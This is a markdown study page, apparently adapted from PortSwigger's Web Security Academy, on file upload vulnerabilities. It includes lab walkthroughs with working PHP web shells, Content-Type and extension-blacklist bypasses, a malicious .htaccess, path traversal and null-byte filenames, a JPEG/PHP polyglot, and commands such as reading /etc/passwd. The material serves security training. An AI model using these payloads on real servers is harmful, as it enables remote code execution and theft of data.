# File Upload Vulnerabilities — PortSwigger Web Security Academy

[🇮🇩 Bahasa Indonesia](file-upload-id.md)

﷽

## What are file upload vulnerabilities?

![file upload vulnerabilities](images/overview/file-upload.png)

File upload vulnerabilities are when a web server allows to upload files to its filesystem without sufficiently validating things like their name, type, contents, or size. Failing to properly enforce restrictions on these could mean that even a basic image upload function can be used to upload arbitrary and potentially dangerous files intead. This could even include server-side script files that enable remote code execution.

In some cases, the act of uploading the file is in itself enough to cause damage. Other attacks may involve a follow-up HTTP request for the file, typically to trigger its execution by the server.

## What is the impact of file upload vulnerabilities?

The impact of file upload vulnerabilities generally depends on two key factors:

- Which aspect of the file the website fails to validate properly, whether that be its size, type, contents, and so on.
- What restrictions are imposed on the file once it has been successfully uploaded.

In the wort case scenarion, the file's type isn't validated properly, and the server configuration allows certain types of file (such as `.php` and `.jsp`) to be executed as code. In this case, an attacker could potentially upload a server-side code file that functions as a web shell, effectively granting them full control over the server.

## What is the impact of file upload vulnerabilities? - Continued

If the filename isn't validated properly, this could allow an attacker to overwrite critical files simply by uploading a file with the same name. If the server is also vulnerable to directory traversal, this could mean attacker are even able to upload files to unacticipated locations.

Failing to make sure that the size of the file within expected thresholds could also enable a form of denial-of-service (DoS) attack, whereby the attacker fills the available disk space.

## How do file upload vulnerabilities arise?

Given the fairly obvious dangers, it's rare for websites in the wild to have no restrictions whatsoever on which files users are allowed to upload. More commonly, developers implement what they believe to be robust validation that is either inherently flawed or can be easily bypassed.

For example, they may attempt to blacklist dangerous file types, but fail to account for parsing discrepancies checking the file extensions. As with any blacklist, it's also easy to accidentally omit more obscure file types that may still be dangerous.

In other case, the websites may attempt to check the file type by verifying properties that can be easily manipulated by an attacker using tools like Burp Proxy or Repeater.

Ultimately, even robust validation measures may be applied inconsistently across the network of hosts and directories that form the website, resulting in discrepancies that can be exploited.

## How do web servers handle requests for static files?

Befor we look at how to exploit file upload vulnerabilities, it's important that you have a basic understanding of how servers handle requests for statc files.

Historically, websites consisted almost entirely of static files that would be served to users when requested. As a result, the path of each request could be mapped 1:1 with the hierarchy of directories and files on the server's filesystem. Nowdays, websites are increasingly dynamic and the path of a request often has no direct relationship to the filesystem at all. Nevertheless, web servers still deal with requests for some static files, including stylesheets, images, and so on.

## How do web servers handle requests for static files? - Continued

The process for handling these static files is still largely the same. At some point, the server parses the path in the request to identify the file extension. It then uses this to determine the type of the file being requested, typically by comparing it to a list of preconfigured mappings between extenstions and MIME types. What happens next depends on the fle type and the server's configuration.

- If this files type is non-executable, such as an image or a static HTML page, the server may just send the file's contents to the client in an HTTP response.
- If the file type is executable, such as a PHP file, and the server is configured to execute files of this type, it will assign variables based on the headers and parameters in the HTTP request before running the script. The resulting output may then be sent to the client in an HTTP response.
- If the file type is executable, but the server is not configured to execute files of this type, it will generally respond with an error. However, in some cases, the contents of the file may still be served to the clients as plain text. Suc misconfiguration can occasionally be exploited to leak source code and other sensitive information. You can see an example of this in our information disclosure learing materials.

> Tip: The `Content-Type` response header may provide clues as to what kind of file the server thinks it has served. If this header hasn't been explicitly set by the application code, it normally contains the result of the file extension/MIME type mapping.

Now that you're familiar with the key concepts, let's look at how you can potentially exploit these kinds of vulnerabilities.

## Exploiting unrestricted file uploads to deploy a web shell

From a security perspective, the worst possible scenario is when a website allows you to upload server-side scripts, such as PHP, Java, or Python files, and is also configured to execute them as code. This makes it trivial to create your own web shell on the server.

> Webshell: A web shell is a malicious script that enables an attacker to execute arbitrary commands on a remote web server simply by sending HTTP requests to the right endpoint.

If you're able to successfully upload a web shell, you effectively have full control over the server. This means you can read and write arbitray files, exfiltrate sensitive data, even use the server to pivot attakcs against bot internal infrastructure and other servers outside the network. For example, the following PHP one-liner could be used to read arbitrary files from the server's filesystem:

```php
<?php echo file_get_contents('/path/to/target/file'); ?>
```
Once uploaded, sending a request for this malicious file will return target file's contents in the response.

A more versatile web shell may look something like this:

```php
<?php echo system($_GET['command']); ?>
```
This script enables you to pass an arbitrary system command via a query parameter as follows:

```
GET /example/exploit.php?command=id HTTP/1.1
```

### Lab: Remote code execution via web shell upload

This lab contains a vulnerable image upload function. It doesn't perform any validation on the files users upload before storing them on the server's filesytem.

<details>
<summary>Lab details, screenshots & walkthrough 0.1</summary>

To solve the lab, upload a basic PHP web shell and use it to exfiltrate the contents of the file `/home/carlos/secret`. Submit this secret using the button provided in the lab banner.

You can log in to your own account using the following credentials:`wiener:peter`

**Screenshots:**

![Login page — lab: RCE via web shell upload (not solved)](images/lab-0.1-remote-code-execution-via-web-shell-upload/01-login.png)

![My Account — logged in as wiener:peter](images/lab-0.1-remote-code-execution-via-web-shell-upload/02-my-account.png)

![Create payload exploit.php in nvim — file_get_contents('/home/carlos/secret')](images/lab-0.1-remote-code-execution-via-web-shell-upload/03-payload-nvim.png)

![File picker — select exploit.php to upload](images/lab-0.1-remote-code-execution-via-web-shell-upload/04-file-picker.png)

![Avatar upload success — no validation, file stored](images/lab-0.1-remote-code-execution-via-web-shell-upload/05-avatar-uploaded.png)

![Message — 'The file avatars/exploit.php has been uploaded'](images/lab-0.1-remote-code-execution-via-web-shell-upload/06-uploaded-message.png)

![Burp HTTP history — avatar upload request captured](images/lab-0.1-remote-code-execution-via-web-shell-upload/07-burp-history.png)

![Repeater — GET /files/avatars/exploit.php executes the shell](images/lab-0.1-remote-code-execution-via-web-shell-upload/08-repeater-request.png)

![My Account — view uploaded avatar](images/lab-0.1-remote-code-execution-via-web-shell-upload/09-my-account-view.png)

![Burp response — leaks /home/carlos/secret](images/lab-0.1-remote-code-execution-via-web-shell-upload/10-burp-response.png)

![Submit solution — paste the secret as Answer](images/lab-0.1-remote-code-execution-via-web-shell-upload/11-submit-solution.png)

![Lab solved — RCE via web shell upload](images/lab-0.1-remote-code-execution-via-web-shell-upload/12-solved.png)

##### Tutorial

1. Login `wiener:peter`, open **My account**.
2. Create payload `exploit.php` (via nvim):
   ```php
   <?php echo file_get_contents('/home/carlos/secret'); ?>
   ```
3. Upload via **Avatar** → select `exploit.php`.
4. In Burp → **Repeater** → `GET /files/avatars/exploit.php` → response contains the secret.
5. Copy the secret → **Submit solution** (Answer) → solved.

##### Reference

<details>
<summary>1. How file upload vulnerabilities work! — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=rPdn88pO7x0
Purpose: 👩‍🎓👨‍🎓 Learn about File Upload vulnerabilities. In this video, we are going to learn about ways on how to exploit file upload vulnerabilities.  

</details>

</details>

## Exploiting flawed validation of file uploads

In the wild, it's unlikely that you'll find a website that has no protection against file upload attacks like we saw in  the previous lab. But just because defenses are in place, that doesn't mean that they're robutst. You can sometimes still exploit flaws in these mechanisms to obtain a webshell for remote code execution.

### Flawed file type validation

When submitting HTML forms, the browser typically sends the provided data in a `POST` request with the content type `application/x-www-form-urlencoded`. This is fine for sending simple text like your name or address. However, it isn't suitable for sending large amounts of binary data, such as an entire image file or a PDF document. In this case, the content type `multipart/form-data` is preferred.

### Flawed file type validation - Continued

Consider a form containing fields for uploading an image, providing a description of it, and entering your username. Submitting such a form might result in a request that looks something like this:

```
POST /images HTTP/1.1
    Host: normal-website.com
    Content-Length: 12345
    Content-Type: multipart/form-data; boundary=---------------------------012345678901234567890123456

    ---------------------------012345678901234567890123456
    Content-Disposition: form-data; name="image"; filename="example.jpg"
    Content-Type: image/jpeg

    [...binary content of example.jpg...]

    ---------------------------012345678901234567890123456
    Content-Disposition: form-data; name="description"

    This is an interesting description of my image.

    ---------------------------012345678901234567890123456
    Content-Disposition: form-data; name="username"

    wiener
    ---------------------------012345678901234567890123456--
```
As you can see, the message body is split into separate parts for each of the form's inputs. Each part contains a `Content-Disposition` header, which provides some basic information about the input field it relates to. These individual parts may also contain their own `Content-Type` header, which tells the server the MIME type of the data that was submitted using this input.

### Flawed file type validation - Continued 1

One way that websites may attempt to validate file uploads is to check that this input-specific `Content-Type` header matches an expected MIME type. If the server is only expecting image files, for example, it may only allow types like `image/jpeg` and `image/png`. Problems can arise when the value of this header is implicitly trusted by the server. If no futher validation is peformed to check whether the contents of the file actually match the supposed MIME type, this defense can be easily bypassed using tools like Burp Repeater.

### Lab: Web shell upload via Content-Type restriction bypass

This lab contains a vulnerable image upload function. It attempts to prevent users from uploading unexpected file types, but relies on checking user-controlable input to verify this.

<details>
<summary>Lab details, screenshots & walkthrough 0.2</summary>

To solve the lab, upload a basic PHP web shell and use it to exfiltrate the contents of the file `/home/carlos/secret`. Submit this secret using the button provided in the lab banner. You can log in to your own account using the following credentials:`wiener:peter`

**Screenshots:**

![Login page — lab: Content-Type restriction bypass (not solved)](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/01-login.png)

![My Account — logged in as wiener:peter](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/02-my-account.png)

![File picker — select exploit.php](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/03-file-picker.png)

![My Account — before upload](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/04-my-account.png)

![Upload rejected — 'application/x-php not allowed' (only image/jpeg, image/png)](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/05-upload-rejected.png)

![Burp HTTP history — upload request captured](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/06-burp-history.png)

![Repeater — upload request with Content-Type: application/x-php](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/07-repeater.png)

![Repeater — change Content-Type to image/jpeg (bypass the check)](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/08-repeater-2.png)

![Repeater — GET /files/avatars/exploit.php returns the secret](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/09-get-file.png)

![Submit solution — paste the secret as Answer](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/10-submit.png)

![Lab solved — Content-Type restriction bypass](images/lab-0.2-web-shell-upload-via-content-type-restriction-bypass/11-solved.png)

##### Tutorial

1. Login `wiener:peter`, open **My account**.
2. Create `exploit.php`: `<?php echo file_get_contents('/home/carlos/secret'); ?>`.
3. Upload via **Avatar** → rejected (`application/x-php not allowed`).
4. In Burp **Repeater**, change `Content-Type: application/x-php` → `image/jpeg`.
5. Resend → upload success → `GET /files/avatars/exploit.php` → secret.
6. Submit secret → solved.

##### Reference

<details>
<summary>2. Web Shell Upload via Content-Type Restriction Bypass — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=QHhn0-ermck
Purpose: 👩‍🎓👨‍🎓 Learn about File Upload vulnerabilities. This lab attempts to prevent users from uploading unexpected file types, but relies on checking user-controllable input to verify this. To solve the lab, we'll upload a basic PHP web shell and use it to exfiltrate the contents of a "secret" file.

</details>

</details>

## Preventing file execution in user-accessible directories

While it's clearly better to prevent dangerous file types being uploaded in the first place, the second line of defense is to stop the server from executing any scripts that do slip through the net.

As a precaution, servers generally only run scripts whose MIME type they have been explicitly configured to execute. Otherwise, they may just return some kind of error message or, in some cases, serve the contents of the file as plain text instead:

```
GET /static/exploit.php?command=id HTTP/1.1
    Host: normal-website.com


    HTTP/1.1 200 OK
    Content-Type: text/plain
    Content-Length: 39

    <?php echo system($_GET['command']); ?>
```
## Preventing file execution in user-accessible directories- Continued

This behaviour is potentially interesting in its own right, as it way to leak source code, but it nullifies any attempt to create a web shell.

This kind of configuraton often differs between directories. A directory to which user-supplied files are uploaded will likely have much stricter controls than ofter locations on the filesystem that are assumed to be out of reach for end users. If you can find a way to upload a script to a different directory that's not supposed to contain user-supplied files, the server may execute your script after all.

> Tip: Web servers often use the `filename` field in `multipart/form-data` requests to determine the name and location where the file should be saved.

You should also note that though you may send all of your requests to the same domain name, this often points to a reverse proxy server of some kind, such as a load balancer. Your requests will often be handled by additional servers behind the scenes, which may also be configured differently.

### Lab: Web shell upload via path traversal

This lab contains a vulnerable image upload function. The server is configured to prevent execution of user-supplied files, but this restriction can be bypassed by exploiting a secondary vulnerability.

<details>
<summary>Lab details, screenshots & walkthrough 0.3</summary>

To solve the lab, upload a basic PHP web shell and use it to exfiltrate the contents of the file `/home/carlos/secret`. Submit this secret using the button provided in the lab banner. You can log in to your own account using the following credentials:`wiener:peter`.

**Screenshots:**

![Login page — lab: path traversal (not solved)](images/lab-0.3-web-shell-upload-via-path-traversal/01-login.png)

![My Account — logged in as wiener:peter](images/lab-0.3-web-shell-upload-via-path-traversal/02-my-account.png)

![Payload folder — collect-secret.php ready](images/lab-0.3-web-shell-upload-via-path-traversal/03-payload-folder.png)

![First upload — file stored under avatars/ (not executed)](images/lab-0.3-web-shell-upload-via-path-traversal/04-first-upload-avatar-dir.png)

![Burp HTTP history — avatar upload request](images/lab-0.3-web-shell-upload-via-path-traversal/05-http-history.png)

![Repeater — POST /my-account/avatar](images/lab-0.3-web-shell-upload-via-path-traversal/06-repeater-post-avatar.png)

![Request body — filename field in multipart form](images/lab-0.3-web-shell-upload-via-path-traversal/07-request-body-filename.png)

![Lab still not solved — avatar not executable in avatars/](images/lab-0.3-web-shell-upload-via-path-traversal/08-lab-not-solved.png)

![Upload — avatars/collect-secret.php stored](images/lab-0.3-web-shell-upload-via-path-traversal/09-uploaded-collect-secret.png)

![Burp HTTP history (2) — second upload attempt](images/lab-0.3-web-shell-upload-via-path-traversal/10-http-history-2.png)

![Payload — collect-secret.php contents (file_get_contents)](images/lab-0.3-web-shell-upload-via-path-traversal/11-payload-editor.png)

![Request — filename='../collect-secret.php' (path traversal)](images/lab-0.3-web-shell-upload-via-path-traversal/12-filename-traversal.png)

![Response — Not Found (wrong traversal depth)](images/lab-0.3-web-shell-upload-via-path-traversal/13-response-not-found.png)

![Burp Decoder — inspect/encode the payload](images/lab-0.3-web-shell-upload-via-path-traversal/14-decoder.png)

![Repeater — traversal upload accepted (200)](images/lab-0.3-web-shell-upload-via-path-traversal/15-repeater-traversal-upload.png)

![Repeater — GET /files/collect-secret.php executes the shell](images/lab-0.3-web-shell-upload-via-path-traversal/16-get-files-collect-secret.png)

![My Account — view avatar after traversal](images/lab-0.3-web-shell-upload-via-path-traversal/17-my-account-avatar.png)

![404 Not Found — wrong path attempt](images/lab-0.3-web-shell-upload-via-path-traversal/18-404-not-found.png)

![Secret — file_get_contents output (/home/carlos/secret)](images/lab-0.3-web-shell-upload-via-path-traversal/19-secret-extracted.png)

![My Account — refresh](images/lab-0.3-web-shell-upload-via-path-traversal/20-my-account.png)

![Lab solved — path traversal upload](images/lab-0.3-web-shell-upload-via-path-traversal/21-lab-solved.png)

##### Tutorial

1. Log in with `wiener:peter` and open **My account**.
2. Create the payload `collect-secret.php`:
   ```php
   <?php echo file_get_contents('/home/carlos/secret'); ?>
   ```
3. Intercept the avatar upload (`POST /my-account/avatar`) and send it to **Repeater**.
4. Change the `filename` in the multipart body to use path traversal:
   ```text
   filename="../collect-secret.php"
   ```
5. Send the request — the file is stored outside `avatars/` (response `200`).
6. Request `GET /files/collect-secret.php` — the PHP executes and returns the secret.
7. Submit the secret in the lab banner — **lab solved**.

##### Reference

<details>
<summary>3. Web Shell Upload via Path Traversal — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=7mISCBhwcXM
Purpose: 👩‍🎓👨‍🎓 Learn about File Upload vulnerabilities. This lab's server is configured to prevent execution of user-supplied files, but this restriction can be bypassed by exploiting a secondary vulnerability. To solve the lab, we'll upload a basic PHP web shell and use it to exfiltrate the contents of a "secret" file.

</details>

</details>

## Insufficient blacklisting of dangerous file types

One of the more obvious ways of preventing users from uploading malicious scripts is to blacklist potentially dangerous file extensions like `.php`. The practice of blacklisting is inherently flawed as it's difficult to explicity block every possible file extension that could be used to execute code. Such blacklists can sometimes be bypassed by using lesser known, alternative file extensions that may still be executable, such as `.php5`, `.shtml`, and so on.

### Overriding the server configuration

As we disccussed in the previous section, servers typically won't execute files unless they have been configured to do so. For example, before an Apache server will execute PHP files requested by a client, developers might have to add the following directives to their `/etc/apache2/apache2.conf` file:

```
LoadModule php_module /usr/lib/apache2/modules/libphp.so
    AddType application/x-httpd-php .php
```
Many server also allow developers to create special configuration files within individual directories in order to override or add to one or more of the global settings. Apache servers, for example, will load a directory-specific configuration from a file called `.htaccess` if one is present.

### Overring the server configuration - Continued

Similarly, developers can make directory-specific configuration on IIS servers using a `web.config` file. This might include directives such as the following, which in this case allows JSON files to be served to users:

```html
<staticContent>
    <mimeMap fileExtension=".json" mimeType="application/json" />
    </staticContent>
```
Web servers use these kinds of configuration files when present, but you're not normally allowed to access them using HTTP requests. However, you may occasionally find servers that fail to stop you from uploading your own malicious configuration file. In this case, even if the file extension you need is blacklisted, you may be able to trick the server into mapping an arbitrary, custom file extension to an executable MIME type.

### Lab: Web shell upload via extension blacklist bypass

This lab contains a vulnerable image upload function. Certain file extensions are blacklisted, but this defense can be bypassed due to a fundamental flaw in the configuration of this blacklist.

<details>
<summary>Lab details, screenshots & walkthrough 0.4</summary>

To solve the lab, upload a basic PHP web shell, then use it to exfiltrate the contents of the file `/home/carlos/secret`. Submit this secret using the button provided in the lab banner. You can log in to your own account using the following credentials:`wiener:peter`

>Hint: You need to upload two different files to solve this lab.

**Screenshots:**

![Login page — lab: extension blacklist bypass (not solved)](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/01-login.png)

![My Account — logged in as wiener:peter](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/02-my-account.png)

![Payload folder — collect-secret.php + .htaccess](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/03-payload-folder.png)

![My Account — before upload](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/04-my-account-2.png)

![Upload rejected — 'Sorry, php files are not allowed'](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/05-php-not-allowed.png)

![Burp HTTP history — upload request](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/06-http-history.png)

![Repeater — POST /my-account/avatar (php blocked)](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/07-repeater-post-php.png)

![Upload .htaccess — 'addType application/x-httpd-php .133t' (200)](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/08-htaccess-upload.png)

![Repeater — GET /files/avatars/.htaccess](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/09-get-htaccess.png)

![403 Forbidden — .htaccess not directly accessible](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/10-403-forbidden.png)

![Upload shell as collect-secret.133t (maps to PHP via .htaccess)](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/11-upload-133t.png)

![Repeater — GET /files/avatars/collect-secret.133t executes](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/12-get-133t.png)

![Secret — file_get_contents output (/home/carlos/secret)](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/13-secret.png)

![Submit solution — paste the secret as Answer](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/14-answer-submit.png)

![Lab solved — extension blacklist bypass](images/lab-0.4-web-shell-upload-via-extension-blacklist-bypass/15-lab-solved.png)

##### Tutorial

1. Log in with `wiener:peter` and open **My account**.
2. Try uploading `collect-secret.php` — the server rejects it (`Sorry, php files are not allowed`).
3. Upload a custom `.htaccess` that maps an arbitrary extension to PHP:
   ```apache
   addType application/x-httpd-php .133t
   ```
4. Upload the web shell with that extension, `collect-secret.133t`:
   ```php
   <?php echo file_get_contents('/home/carlos/secret'); ?>
   ```
5. Request `GET /files/avatars/collect-secret.133t` — the `.htaccess` makes Apache run it as PHP.
6. The response returns the secret — submit it in the lab banner — **lab solved**.

##### Reference

<details>
<summary>4. Web Shell Upload via Denylist Bypass! — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=b6R_DRT5CqQ
Purpose: 👩‍🎓👨‍🎓 Learn about File Upload vulnerabilities. In this video, we are going to learn how we can bypass a denylist on an Apache web server.

</details>

</details>

### Obfuscating file extensions

Even the most exhaustive blacklists can potentially be bypassed using classic obfuscation techniques. Let's say the validation code is case sensitive and fails to recognize that `exploit.pHp` is in fact a `.php` file. If the code that subsequently maps the file extension to a MIME type is not case sensitive, this discrepancy allows you to sneak malicious PHP files past validation that may eventually be executed by the server.

You can also achieve similar results using the following techniques:

- Provide multiple extensions. Depending on the algorithm used to parse the filename, the following file may be interpreted as either a PHP file or JPG image: `exploit.php.jpg`
- Add trailing characters. Some components will strip or ignore trailing whitespaces, dots, and suchlike: `exploit.php`.
- Try using the URL encoding (or double URL encoding) for dots, forward slashes, and backward slashes. If the value isn't decoded when validating the file extension, but is later decoded server-side, this can also allow you to upload malicious files that would otherwise be blocked: `exploit%2Ephp`.
- Add semicolons or URL-encoded null byte characters before the file extenion. If validation is written in a high-level languange like PHP or Java, but server processes the file using lower-level functions in C/C++, for example, this can cause discrepancies in what i treated as the end of the filename: `exploit.asp;.jpg` or `exploit.asp%00.jpg`.
- Try using multibyte unicode characters, which may be converted to null bytes and dots after unicode conversion or normalization. Sequence like `xC0 x2E`, `xC4 xAE` or `xC0 xAE` may be translated to `x2E` if the filename parsed as a UTF-8 string, but then converted to ASCII characters before being used in a path.

### Obfuscating file extensions - Continued

Other defenses involve stripping or replacing dangerous extensions to prevent the file from being executed. If this transformation isn't applied recursively, you can position the prohibited string in such a way that removing it still leaves behind a valid file extension. For example, consider what happens if you strip `.php` from the following filename:

```
exploit.p.php
```
This is just a small selection of the marry ways it's possible to obfuscate file extensions.

### Lab: Web shell upload via obfuscated file extension

This lab contains a vulnerable image function. Certain file extensions are blacklisted, but this defense can be bypassed using a classic obfuscation tehcnique.

<details>
<summary>Lab details, screenshots & walkthrough 0.5</summary>

To solve the lab, upload a basic PHP web shell, then use it to exfiltrate the contents of the file `/home/carlos/secret`. Submit this secret using the button provided in the lab banner. You can log in to your own account using the following credentials: `wiener:peter`.

**Screenshots:**

![Login page — lab: obfuscated file extension (not solved)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/01-login.png)

![My Account — logged in as wiener:peter](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/02-my-account.png)

![Payload folder — collect-secret.php](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/03-payload-folder.png)

![My Account — before upload](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/04-my-account-2.png)

![Upload rejected — 'Sorry, only JPG & PNG files are allowed'](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/05-jpg-png-only.png)

![Burp HTTP history — upload request](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/06-http-history.png)

![Repeater — POST /my-account/avatar (php blocked)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/07-repeater-post-php.png)

![Upload obfuscated name — filename='collect-secret.php.jpg' (200)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/08-upload-php-jpg.png)

![Repeater — GET /files/avatars/collect-secret.php.jpg (served as image)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/09-get-php-jpg.png)

![Not executed — .jpg served as image, PHP not run](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/10-not-executed.png)

![Reference — ASCII table (for %00 null byte)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/11-ascii-table.png)

![Upload with null byte — filename='collect-secret.php%00.jpg' (200)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/12-upload-nullbyte.png)

![Repeater — GET /files/avatars/collect-secret.php (runs as PHP)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/13-get-php.png)

![Secret — file_get_contents output (/home/carlos/secret)](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/14-secret.png)

![My Account — refresh](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/15-my-account-3.png)

![Lab solved — obfuscated file extension](images/lab-0.5-web-shell-upload-via-obfuscated-file-extension/16-lab-solved.png)

##### Tutorial

1. Log in with `wiener:peter` and open **My account**.
2. Try uploading `collect-secret.php` — the server rejects it (`Sorry, only JPG & PNG files are allowed`).
3. Obfuscate the extension so the blacklist only sees the trailing `.jpg`:
   ```text
   filename="collect-secret.php.jpg"
   ```
   The upload succeeds, but Apache serves it as an image (not executed).
4. Use a null byte to truncate the saved filename back to `.php`:
   ```text
   filename="collect-secret.php%00.jpg"
   ```
5. Request `GET /files/avatars/collect-secret.php` — the file runs as PHP.
6. The response returns the secret — submit it in the lab banner — **lab solved**.

##### Reference

<details>
<summary>5. Web Shell Upload via Obfuscated File Extension — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=GnUfp6z_Vu4
Purpose: 👩‍🎓👨‍🎓 Learn about File Upload vulnerabilities. Certain file extensions are blacklisted in this lab, but this defense can be bypassed using a classic obfuscation technique. To solve the lab, we'll upload a basic PHP web shell and use it to exfiltrate the contents of a "secret" file.

</details>

</details>

## Flawed validation of the file's contents

Instead of implicitly trusting the `Content-Type` specified in a request, more secure servers try to verify that the contents of the file actually match what is expected.

In the case of an image upload function, the server might try to verify certain intrinsic properties of an image, such as its dimensions. If you try uploading a PHP script, for example, it won't have any dimensions at all. Therefore, the server can deduce that it can't possibly be an image, and reject the upload accordingly.

## Flawed validation of the file's contents - Continued

Similarly, certain file types may always contain a specific sequence of bytes in their header or footer. These can be used like a fingerprint or signature to determine whether the contents match the expected type. For example, JPEG files always begin with the bytes `FF D8 FF`.

This is a much more robust way of validating the file type, but event this isn't foolproof. Using special tools, such as ExifTool, it can be trivial to create a polygot JPEGE file containing malicious code within its metadata.

### Lab: Remote code execution via polyglot web shell upload

This lab contains a vulnerable image upload function. Although it checks the contents of the file to verify that is a genuine image, it is still possible to upload and execute server-side code.

<details>
<summary>Lab details, screenshots & walkthrough 0.6</summary>

To solve the lab, upload a basic PHP webshell, then use it to exfiltrate the contents of the file `/home/carlos/secret`. Submit this secret using the button provided in the lab banner. You can log in to your own account using the following credentials: `wiener:peter`.

**Screenshots:**

![Login page — lab: polyglot web shell (not solved)](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/01-login.png)

![My Account — logged in as wiener:peter](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/02-my-account.png)

![Payload folder — collect-secret.php](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/03-payload-folder.png)

![Lab still not solved](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/04-lab-not-solved.png)

![Upload rejected — 'Error: file is not a valid image'](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/05-upload-phpjpg-error.png)

![Burp HTTP history — upload request](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/06-http-history.png)

![Repeater — POST /my-account/avatar (rce.php)](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/07-repeater-post-rce.png)

![Research — polyglot JPEG + PHP (valid image header + code)](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/08-polyglot-research.png)

![File manager — rce.jpg polyglot file](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/09-file-manager-rce-jpg.png)

![My Account — before upload](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/10-my-account-2.png)

![Upload rce.jpg — valid JPEG, passes content check](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/11-upload-rce-jpg.png)

![Repeater — POST rce.jpg (200)](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/12-post-rce-jpg.png)

![Upload rce.php as image/jpeg — polyglot accepted (200)](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/13-upload-rce-php-polyglot.png)

![Repeater — GET /files/avatars/rce.php executes the polyglot](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/14-get-rce-php.png)

![RCE — /files/avatars/rce.php?command=id](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/15-command-id.png)

![RCE — ?command=cat /etc/passwd](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/16-command-passwd.png)

![Repeater — GET rce.php (command execution)](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/17-get-rce.png)

![RCE — ?command=cat /home/carlos/secret leaks the secret](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/18-command-secret.png)

![RCE — ?command=cat /home/carlos/secret | uniq](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/19-command-secret-uniq.png)

![My Account — refresh](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/20-my-account-3.png)

![Lab solved — polyglot web shell RCE](images/lab-0.6-remote-code-execution-via-polyglot-web-shell-upload/21-lab-solved.png)

##### Tutorial

1. Log in with `wiener:peter` and open **My account**.
2. Try uploading a normal `collect-secret.php.jpg` — rejected (`Error: file is not a valid image`).
3. Build a **polyglot** file `rce.php` that is a valid JPEG with PHP appended — no ExifTool needed, just glue a real JPEG and the code together:
   ```bash
   cat any-valid.jpg shell.php > rce.php
   ```
   `shell.php` contains:
   ```php
   <?php echo system($_GET['command']); ?>
   ```
   The file keeps the JPEG header (passes the image check) and still ends with PHP.
4. Upload `rce.php` with `Content-Type: image/jpeg` — the content check sees a valid image and accepts it.
5. Request `GET /files/avatars/rce.php` — the PHP executes.
6. Run commands via the `command` parameter:
   ```text
   /files/avatars/rce.php?command=id
   /files/avatars/rce.php?command=cat /etc/passwd
   /files/avatars/rce.php?command=cat /home/carlos/secret
   ```
7. The response returns the secret — submit it in the lab banner — **lab solved**.

##### Reference

<details>
<summary>6. Web Shell via Polyglot File Upload! — Intigriti</summary>

Platform: YouTube
Video: https://www.youtube.com/watch?v=uGk5_yDbSeQ
Purpose: 👩‍🎓👨‍🎓 Learn about File Upload vulnerabilities. In this video, we are going to learn how we can insert code into the metadata of a file. We are also going to look at how we can create polyglot files leading to sanitization routine bypasses.  

</details>

</details>

## Exploiting file upload race conditions

